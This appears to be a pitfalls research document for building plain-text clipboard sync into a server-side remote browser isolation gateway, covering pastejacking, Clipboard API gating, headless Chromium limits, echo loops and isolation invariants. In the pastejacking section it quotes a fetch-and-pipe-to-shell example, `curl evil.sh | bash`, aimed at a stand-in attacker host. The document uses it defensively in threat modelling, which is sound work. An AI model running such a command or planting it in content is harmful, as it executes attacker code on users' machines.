# Pitfalls Research

**Domain:** Bidirectional plain-text clipboard sync for a server-side Remote Browser Isolation (RBI) gateway (v5.0 "Transparent Clipboard Sync")
**Researched:** 2026-07-09
**Confidence:** HIGH (browser Clipboard API behaviors and pastejacking are source-cited; headless-Chromium limits cross-checked against `.planning/research/STACK.md`; invariant IDs from `docs/ARCHITECTURE.md`).

Phase labels below are the **logical clipboard phases** the roadmap should create (this is pre-roadmap research):

- **Phase A — Wire protocol + envelope + bounds:** add a `clipboard` type to `controlMessage`, both directions, with a hard size cap.
- **Phase B — Local→remote paste:** client reads local clipboard on the paste gesture; server seeds Chromium clipboard via CDP + dispatches Ctrl+V.
- **Phase C — Remote→local copy:** server injects an in-page copy/cut hook; forwards captured text; client writes the local clipboard.
- **Phase D — Normalization + echo/loop hardening.**
- **Phase E — Isolation regression + security-review gate (final).**

## Critical Pitfalls

### Pitfall 1: Pastejacking / clipboard-injection (server→client payload stuffing)

**What goes wrong:**
A malicious isolated page places a dangerous string on the *user's local* clipboard via the remote→local copy channel — e.g. a "copy this command" button whose real clipboard content is `curl evil.sh | bash`, or hidden text swapped in on `copy`. The user later pastes it into a local terminal/shell and executes attacker code. This is MITRE ATT&CK T1204.004 (User Execution: Malicious Copy and Paste) and the classic "pastejacking"/"clipboard hijacking" vector, now weaponized in fake-CAPTCHA / "verify you are human" campaigns that inject PowerShell into the clipboard.

**Why it happens:**
The remote→local channel forwards whatever the page put on its clipboard. Because v5.0 is intentionally **transparent** (no DLP, no inspection), there is no content gate. Developers either (a) forget this risk exists, or (b) over-react and add a confirmation dialog that violates the transparency directive.

**How to avoid (v5.0 posture — conscious accepted residual, not an oversight):**
- Frame it correctly: GlassGate runs the page's JS *server-side*, and the copied text lands on the local clipboard exactly as it would if the user browsed that site natively. **v5.0 does not add new pastejacking risk versus native browsing** — a native tab can already `navigator.clipboard.writeText("evil")` on a `copy` gesture. Transparent = indistinguishable from native, including this residual. Document it as an **explicitly accepted risk**, owned by the future DLP milestone.
- Do NOT invent a confirmation dialog (co-driver directive). Do NOT auto-execute anything.
- Constrain the blast radius to what native already allows: forward **`text/plain` only** (never `text/html` / rich formats that hide payloads behind display text), enforce the size cap, and log clipboard sync events (session-scoped, size + direction, NOT content) so a future audit/DLP layer has a seam.
- Record the acceptance in `.planning/MILESTONE-SECURITY-REVIEW.md` so it is a decision, not a gap.

**Warning signs:**
- A design doc proposes forwarding `text/html` "to preserve formatting" — that widens the vector beyond native.
- Anyone argues the feature is "safe because it's isolated" without noting the local-clipboard endpoint is the user's real machine.

**Phase to address:** Phase C (constrain to text/plain + logging seam) and Phase E (record the accepted residual in the security review). Revisited in the future DLP milestone.

---

### Pitfall 2: Browser Clipboard API gating gotchas (gesture / focus / permission / secure-context)

**What goes wrong:**
`navigator.clipboard.writeText()`/`readText()` throw `NotAllowedError` or `"Document is not focused"` DOMExceptions, so paste/copy silently does nothing intermittently. Typical triggers: calling `readText()` without a user gesture; calling it while the tab/document is not focused (Chrome throws "Document is not focused"); running over an insecure context; or `clipboard-read` permission not granted/prompted.

**Why it happens:**
The async Clipboard API has four independent preconditions and developers satisfy only some: **(1) secure context** (HTTPS — localhost counts, so GlassGate is fine here); **(2) transient activation / user gesture** — required for `writeText` in most browsers; **(3) document focus** — `readText` throws if `!document.hasFocus()` in Chrome; **(4) the Permissions API** `clipboard-read` grant, which the async API will auto-prompt for.

**How to avoid:**
- Drive local→remote paste from the **actual `paste` gesture** (a `paste` event or a Ctrl+V keydown handler) so transient activation is present by construction — never a timer/poll.
- Drive remote→local write from the server-push handler; if `writeText` rejects because the tab isn't focused, retry on the next `focus`/`visibilitychange` (queue the last value) rather than dropping it.
- Confirm the localhost client is served over a secure context; assert `window.isSecureContext` and `navigator.clipboard` presence at bridge init and degrade loudly (log) rather than silently.
- Feature-detect and handle promise rejection on every clipboard call — never assume success.

**Warning signs:**
- Console shows `NotAllowedError` or `DOMException: Document is not focused` during copy/paste.
- Paste works on the first gesture then fails on repeat (classic missing-activation / lost-focus pattern).

**Phase to address:** Phase B (paste gesture path) and Phase C (write-on-focus retry).

---

### Pitfall 3: Headless-Chromium clipboard limitations (server side)

**What goes wrong:**
On the server-side Chromium, `navigator.clipboard.readText()` polling returns nothing/permission errors headless, and `Input.insertText` "pastes" text into a field but the site's real `paste` handler never fires — so editors/SPAs that intercept paste receive nothing, or clipboard-reading site code sees an empty clipboard.

**Why it happens:**
Headless Chromium has no window-manager clipboard owner and applies the same gesture/permission gating; and `InputInsertText` types characters into a focused editable — it does **not** synthesize a `paste` ClipboardEvent (`STACK.md`, grade HIGH). Teams reach for `InsertText` because it already exists in `internal/input`, and it looks like it works on plain `<input>` fields.

**How to avoid (per `STACK.md`, grade HIGH; no Xvfb, no external binary needed on Chromium v149 `--headless=new`):**
- **Paste into page (Phase B):** grant `Browser.setPermission` `clipboard-read`/`clipboard-write`, seed the clipboard with `Runtime.evaluate(navigator.clipboard.writeText(text))`, THEN dispatch Ctrl+V via `Input.dispatchKeyEvent` so the site's real `paste` handler fires. Do NOT rely on `InsertText` alone.
- **Copy from page (Phase C):** do NOT poll `navigator.clipboard.readText()` (unreliable headless). Instead inject an in-page `copy`/`cut` hook (`Page.addScriptToEvaluateOnNewDocument` + a go-rod `page.Expose` binding) that reads `event.clipboardData`/`getSelection()` and forwards over the WS.
- Keep the whole mechanism pure-CDP / pure-Go so both build legs (`go build` and `CGO_ENABLED=0 go build ./...`) ship it — no `xclip`/`xdotool` dependency.

**Warning signs:**
- Paste populates a plain text box but a rich editor (contenteditable) stays empty.
- Copy works only when the browser is headed, not headless (a sign of a WM-clipboard dependency).

**Phase to address:** Phase B (paste injection) and Phase C (copy hook).

---

### Pitfall 4: Text normalization & payload bounds (CRLF/LF, unicode, empty, oversize)

**What goes wrong:**
Line endings flip (Windows client CRLF vs Linux Chromium LF) producing doubled/blank lines; multi-byte UTF-8 (emoji/CJK) corrupts if sliced by bytes; an empty clipboard read overwrites the *other* side's good content with `""`; a huge paste (e.g. a copied log file) exceeds the wire budget and either wedges or gets silently dropped.

**Why it happens:**
Clipboard text crosses OS boundaries; naive code concatenates/slices bytes, treats "" as valid content, and forgets that `readText()` returns `""` for empty/non-text clipboards. The uplink is already bounded (`c.SetReadLimit(1 << 20)` — 1 MiB — in `handleWS`) so an oversize client→server paste is *rejected by the read limit* (can drop the connection) unless the client caps first; the server→client push has **no** browser-side read limit (MAP.md O26-B), so the server must enforce the cap itself.

**How to avoid:**
- Normalize to a canonical wire form (LF on the wire), convert per-endpoint as needed; never assume the two OSes match.
- Treat text as UTF-8 runes end-to-end; never byte-slice for truncation — truncate on rune boundaries.
- Empty-clipboard is a **no-op**, not a sync: skip sending `""`, and never overwrite a side with empty.
- Enforce a hard size cap ≤ 1 MiB on BOTH directions (client caps before sending so it stays under `SetReadLimit`; server caps its push explicitly). Over-cap → truncate-with-marker or drop-with-log, never wedge the socket.
- Strip/handle embedded NUL and control characters defensively.

**Warning signs:**
- Pasted multi-line text gains blank lines between every line (CRLF doubling).
- Emoji/CJK becomes `` / mojibake.
- A large paste hangs the session or trips the read-limit close.

**Phase to address:** Phase A (bounds on the envelope) + Phase D (normalization).

---

### Pitfall 5: Feedback loops & races (echo storm, copy-then-immediate-read)

**What goes wrong:**
Once both directions are wired: server pushes copied text → client writes it to the local clipboard → the client's own clipboard-change/paste path re-sends it to the server → server re-seeds and (if it dispatches copy) pushes again → **infinite echo storm** saturating the WS. Or: after seeding the remote clipboard for a paste, code immediately reads it back and treats its own write as new remote content. Or: a paste arrives mid-navigation and races the page load.

**Why it happens:**
Bidirectional sync without a de-dup / origin marker treats every clipboard mutation as fresh, including the ones it just caused. Each direction is built and tested in isolation (where no loop exists), and the loop only appears when both are live — exactly the state the "one-way only" bugs in CRD/Kasm never reached.

**How to avoid:**
- Keep a per-session **last-synced value** (hash) per direction; suppress a sync whose payload equals the last value pushed/received (short suppression window) — the standard remote-desktop echo guard.
- Tag the origin of a clipboard mutation (local vs remote) so the receiving side does not re-emit it.
- Never read-back-your-own-write: after seeding the remote clipboard for paste, do not treat the subsequent value as remote-originated.
- Order paste dispatch after navigation settles (the read loop already runs navigation in its own goroutine; keep clipboard dispatch tolerant of a not-yet-ready page — no-op nil page).

**Warning signs:**
- WS traffic spikes with repeated identical clipboard messages.
- Clipboard content "flickers" or reverts; CPU climbs with the session idle.
- Copying once produces N server round-trips.

**Phase to address:** Phase D (echo/loop suppression — the phase that first has BOTH directions live).

---

### Pitfall 6: Regressing an existing isolation invariant

**What goes wrong:**
The clipboard work quietly breaks a load-bearing isolation guarantee: the injected copy-hook script or a new nav path bypasses the **SSRF guard (INV-3)**; clipboard becomes a covert file-exfil path around **download-quarantine (INV-4)**; an exposed CDP binding or seeded clipboard **leaks across sessions (INV-5)** in shared-mode incognito contexts; the server→client push is written by a second goroutine, breaking the **single-writer pump (INV-1)**; or clipboard text reaches the client as HTML/DOM rather than inert text, breaking **UI-01 no-target-HTML-in-client-DOM (INV-7)**; or persistence snapshot/restore is disturbed.

**Why it happens:**
Clipboard touches the browser surface (script injection, CDP permissions), the WS write path, and per-session state — all the same seams the isolation invariants defend. It is easy to add a binding/nav/write without re-checking the invariant it sits next to.

**How to avoid:**
- **INV-1 single-writer:** the remote→local push MUST go through `session.Send` (the pump), never a direct `c.Write`. Add a clipboard message to the same select case discipline.
- **INV-3 SSRF:** the injected copy-hook must not add any fetch/navigation that bypasses `HijackRequests`; clipboard carries text only, no URL fetch.
- **INV-4 download-quarantine:** clipboard is text-only and size-capped; verify it cannot be used to stream file contents out (bounded + text/plain closes the obvious hole; note it explicitly).
- **INV-5 session-isolation:** the `page.Expose` binding and seeded clipboard must be per-session (per incognito `BrowserContext` in shared mode); verify one session cannot read another's clipboard. `addScriptToEvaluateOnNewDocument` must be scoped to the session's page/context.
- **INV-7 no-target-HTML:** client treats received clipboard as an opaque string written via `writeText` — never `innerHTML`/DOM insertion.
- **Persistence:** confirm clipboard state is NOT captured/restored (it's ephemeral) and snapshot/restore behavior is unchanged.

**Warning signs:**
- A code review shows a `c.Write` outside the pump for clipboard.
- The copy hook is installed on the shared browser rather than the per-session context.
- An integration test can read session B's clipboard from session A.

**Phase to address:** Phase E (dedicated isolation regression + security-review gate), with INV-1 enforced from Phase C onward.

---

## Technical Debt Patterns

| Shortcut | Immediate Benefit | Long-term Cost | When Acceptable |
| ---------- | ----------------- | -------------- | ------------------------ |
| Use `InputInsertText` for paste instead of seed+Ctrl+V | Reuses existing `internal/input` code, works on plain `<input>` | Silently fails on contenteditable / paste-intercepting SPAs; no real `paste` event | Never for v5.0 (breaks the "works like native" bar) |
| Poll `navigator.clipboard.readText()` on the server | Simple loop | Unreliable headless, permission/focus errors, wasteful | Never — use the in-page copy hook |
| One direction only (paste OR copy) | Ships faster, demoable | The #1 user complaint across CRD/Kasm; feels broken | Only as an interim internal checkpoint, never as the milestone deliverable |
| Skip echo-suppression "because it seems fine" | Less code | Echo storm the moment both directions run under real use | Never once both directions are live |
| Forward `text/html` for "nicer" paste | Formatting preserved | Widens pastejacking + payload + DLP surface beyond native | Never in v5.0 (future milestone) |

## Integration Gotchas

| Integration | Common Mistake | Correct Approach |
| ----------- | ---------------------- | -------------------- |
| CDP clipboard (go-rod v0.116.2) | Assuming `Input.insertText` fires a `paste` event | Grant `Browser.setPermission`, `writeText`-seed via `Runtime.evaluate`, dispatch Ctrl+V (`STACK.md`) |
| go-rod `page.Expose` binding for the copy hook | Exposing one global binding on the shared browser | Bind per-session page/context so it respects session-isolation (INV-5) |
| Existing `controlMessage` envelope | Adding a new top-level message type / protocol bump | Add one additive field/type; unknown types are already ignored (forward-compatible) |
| WS write path | Writing the copy push from the read loop or a new goroutine | Route through `session.Send` → single-writer pump (INV-1) |
| Uplink read limit | Forgetting the 1 MiB `SetReadLimit` bounds client→server paste | Cap client-side before send; cap server push explicitly (browser has no read limit — O26-B) |

## Performance Traps

| Trap | Symptoms | Prevention | When It Breaks |
| ------ | ---------------- | -------------- | ----------------- |
| Echo storm (bidirectional loop) | WS flooded with identical clipboard messages, idle CPU climbs | Last-synced-value de-dup + origin tag | Immediately once both directions live |
| Large-payload copy/paste | Session stalls or read-limit closes the socket | Hard ≤1 MiB cap both ways; truncate-with-marker | Copying a big file/log (tens of MB) |
| Clipboard polling | Constant CDP/JS calls, wasted CPU per session, scales with session count | Event-driven only (paste gesture + page copy event) | Grows linearly with concurrent sessions |

## Security Mistakes

| Mistake | Risk | Prevention |
| --------- | ------------------- | -------------- |
| Forwarding rich/HTML clipboard | Pastejacking payload hidden behind display text; XSS surface | Plain `text/plain` only in v5.0 |
| No size cap on server→client push | Memory/DoS via giant clipboard; browser has no read limit | Explicit ≤1 MiB cap on the push |
| Global (cross-session) clipboard binding | One session reads another's clipboard (INV-5 break) | Per-session context binding; test cross-session isolation |
| Treating clipboard as safe because "isolated" | Local-clipboard endpoint is the user's real machine (T1204.004) | Accept the native-equivalent residual consciously; log events; defer DLP |
| Rendering received clipboard as DOM | Target-derived HTML in client DOM (INV-7 break) | Write via `writeText` only; never `innerHTML` |

## UX Pitfalls

| Pitfall | User Impact | Better Approach |
| --------- | ------------------ | -------------------- |
| Manual clipboard widget as the primary path | Extra menu + clicks; feels non-native | Gesture-driven seamless sync (localhost secure context) |
| Confirmation dialog per paste | Friction; violates transparency directive; click-through fatigue | Rely on the platform's own gesture/secure-context gating |
| One-way clipboard | Users think it's broken (the CRD/Kasm complaint) | Ship + independently verify both directions |
| Silent failure on permission/focus error | Paste "does nothing", no feedback | Handle rejections; retry-on-focus; log; degrade loudly |

## "Looks Done But Isn't" Checklist

- [ ] **Paste into page:** verify it fires the site's real `paste` handler (test a contenteditable / paste-intercepting SPA), not just a plain `<input>`.
- [ ] **Copy from page:** verify text reaches the *local OS clipboard* (paste it into a native app), not just the client JS var.
- [ ] **Both directions:** verify local→remote AND remote→local independently — the recurring one-way bug.
- [ ] **Unicode/CRLF:** paste emoji/CJK and multi-line Windows text; verify byte-exact, no doubled newlines.
- [ ] **Empty & oversize:** empty clipboard is a no-op; a >1 MiB payload truncates/drops without wedging the socket.
- [ ] **Echo loop:** copy once under both-directions-live; verify exactly one round-trip, no storm.
- [ ] **Isolation:** SSRF (INV-3), download-quarantine (INV-4), session-isolation (INV-5), single-writer (INV-1), no-target-HTML (INV-7), persistence all re-verified green.
- [ ] **Both build legs:** `go build ./...` AND `CGO_ENABLED=0 go build ./...` still compile (pure-CDP mechanism, no external binary).

## Recovery Strategies

| Pitfall | Recovery Cost | Recovery Steps |
| --------- | --------------- | -------------- |
| Echo storm shipped | MEDIUM | Add last-synced-value de-dup + origin tag; add a regression test that copies once and asserts a single round-trip |
| Paste doesn't fire site handlers (used InsertText) | MEDIUM | Switch to seed+Ctrl+V dispatch; re-test contenteditable |
| One-way only in production | MEDIUM | Build the missing direction; add the both-directions checklist as a gate |
| Cross-session clipboard leak | HIGH | Move binding/seed to per-session context; add cross-session isolation test; audit shared-mode |
| Pastejacking incident | HIGH (process) | Bring forward the DLP milestone; add content policy/audit; the v5.0 accepted-residual doc already flags the seam |

## Pitfall-to-Phase Mapping

| Pitfall | Prevention Phase | Verification |
| --------- | ---------------- | --------------------------------- |
| 1 — Pastejacking residual | Phase C (text/plain + log seam) + Phase E (accept in security review) | Security review records it as an accepted, native-equivalent residual; only text/plain crosses |
| 2 — Clipboard API gating (gesture/focus/permission) | Phase B + Phase C | Paste rides real gesture; write retries on focus; no `NotAllowedError`/"not focused" in console during E2E |
| 3 — Headless clipboard limits | Phase B (seed+Ctrl+V) + Phase C (copy hook) | Contenteditable paste fires site handler; copy works headless; both build legs compile |
| 4 — Normalization & bounds | Phase A (bounds) + Phase D (normalize) | Unicode/CRLF byte-exact; empty no-op; >1 MiB truncates/drops without wedge |
| 5 — Feedback loops & races | Phase D | Copy once → exactly one round-trip; no idle CPU climb |
| 6 — Isolation invariant regression | Phase E (INV-1 from Phase C) | INV-1/3/4/5/7 + persistence re-verified; cross-session isolation test passes |

## Sources

- MITRE ATT&CK T1204.004 User Execution: Malicious Copy and Paste: https://attack.mitre.org/techniques/T1204/004/
- Pastejacking / clipboard hijacking (technique, fake-CAPTCHA PowerShell injection): HackTricks https://hacktricks.wiki/en/generic-methodologies-and-resources/phishing-methodology/clipboard-hijacking.html ; Truesec https://www.truesec.com/hub/blog/threat-actors-paste-jacking-remote-code-execution ; Palo Alto LiveCommunity detection https://live.paloaltonetworks.com/t5/community-blogs/detection-of-pastejacking-social-engineering-tactics/ba-p/1247439
- MDN `Clipboard.readText()` (secure-context + security requirements) https://developer.mozilla.org/en-US/docs/Web/API/Clipboard/readText ; `Clipboard.writeText()` https://developer.mozilla.org/en-US/docs/Web/API/Clipboard/writeText ; Clipboard API security considerations (transient activation / permissions): https://developer.mozilla.org/en-US/docs/Web/API/Clipboard_API
- web.dev "Unblocking clipboard access" (async model, permission auto-prompt, `execCommand` legacy): https://web.dev/articles/async-clipboard
- "Document is not focused" DOMException on `readText` (Chrome `hasFocus` gating): https://stackoverflow.com/questions/79538731/ ; https://stackoverflow.com/questions/69425289/ ; Cypress focus/clipboard issue https://github.com/cypress-io/cypress/issues/18198 ; Chromium tracker https://issues.chromium.org/issues/40836365
- "One-way clipboard" real-world failure reports: Chrome Remote Desktop https://support.google.com/chrome/thread/275918447 ; Kasm https://github.com/kasmtech/workspaces-issues/issues/85
- noVNC clipboard protocol primitives (`clipboard` event + `clipboardPasteFrom`): https://novnc.com/noVNC/docs/API.html ; Apache Guacamole clipboard UX/privacy https://guacamole.apache.org/doc/gug/using-guacamole.html
- Cameyo HTML5 clipboard (HTTPS-required, text-only, consent): https://helpcenter.cameyo.com/support/solutions/articles/80000212618-clipboard-support-in-html5-sessions ; https://helpcenter.cameyo.com/support/solutions/articles/80001061605-re-enabling-copy-paste-feature-if-blocked
- GlassGate internals: `docs/ARCHITECTURE.md` (numbered invariants INV-1/3/4/5/7, persistence), `.planning/codebase/MAP.md` (seams + O26-B 1 MiB budget), `.planning/research/STACK.md` (headless CDP clipboard mechanism, grades HIGH), `internal/server/websocket.go` (`controlMessage`/`readLoop`/`session.Send`/`SetReadLimit(1<<20)`), `internal/input/keyboard.go` (`InputInsertText`).

---
*Pitfalls research for: bidirectional plain-text clipboard sync in a server-side RBI gateway*
*Researched: 2026-07-09*
